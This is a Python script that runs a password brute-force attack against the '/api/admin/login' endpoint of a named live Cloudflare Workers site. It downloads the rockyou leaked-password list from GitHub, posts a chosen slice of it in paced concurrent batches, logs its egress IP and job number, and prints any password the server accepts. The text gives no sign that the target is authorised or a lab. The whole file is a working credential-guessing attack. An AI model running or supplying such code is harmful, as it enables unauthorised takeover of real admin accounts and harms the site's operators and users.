import asyncio, aiohttp, sys, time, os, gzip, io, urllib.request
B='https://cergif-skins.studentiknn.workers.dev'
EP='/api/admin/login'
H={'User-Agent':'Mozilla/5.0','Connection':'close'}
start=int(sys.argv[1]); count=int(sys.argv[2]); mins=int(sys.argv[3]) if len(sys.argv)>3 else 20
idx=int(sys.argv[4]) if len(sys.argv)>4 else 0

try:
    ip=urllib.request.urlopen('https://api.ipify.org',timeout=10).read().decode()
except Exception: ip='?'
print('egress ip',ip,'job',idx,flush=True)

URL='https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Leaked-Databases/rockyou.txt.tar.gz'
raw=[]
try:
    import tarfile, io as _io
    data=urllib.request.urlopen(URL,timeout=180).read()
    tf=tarfile.open(fileobj=_io.BytesIO(data))
    raw=tf.extractfile(tf.getnames()[0]).read().decode('utf-8','ignore').split('\n')
    print('rockyou lines',len(raw),flush=True)
except Exception as e:
    print('rockyou fail',e,flush=True)

def gen():
    out=[]
    for l in raw[start:start+count]:
        l=l.strip()
        if l: out.append(l)
    return out
q=gen()
print('cands',len(q),flush=True)
qi=0; lock=asyncio.Lock(); found=[]

async def hit(s,pw):
    try:
        async with s.post(B+EP,json={'password':pw},timeout=12,headers=H) as r:
            return r.status,(await r.text())[:200]
    except Exception as e: return 0,type(e).__name__

async def runner():
    global qi
    s=aiohttp.ClientSession(connector=aiohttp.TCPConnector(limit=40,ttl_dns_cache=600))
    end=time.time()+mins*60
    win=time.time()
    while time.time()<end and qi<len(q):
        b=[]
        async with lock:
            for _ in range(8):
                if qi<len(q): b.append(q[qi]); qi+=1
        if not b: break
        res=await asyncio.gather(*[hit(s,pw) for pw in b])
        for pw,(c,t) in zip(b,res):
            if c==200:
                print('*** FOUND',repr(pw),t,flush=True)
                found.append(pw)
        win+=190
        await asyncio.sleep(max(0.2,win-time.time()))
    await s.close()

async def main():
    await runner()
    print('done sent',qi,'found',found,flush=True)
asyncio.run(main())
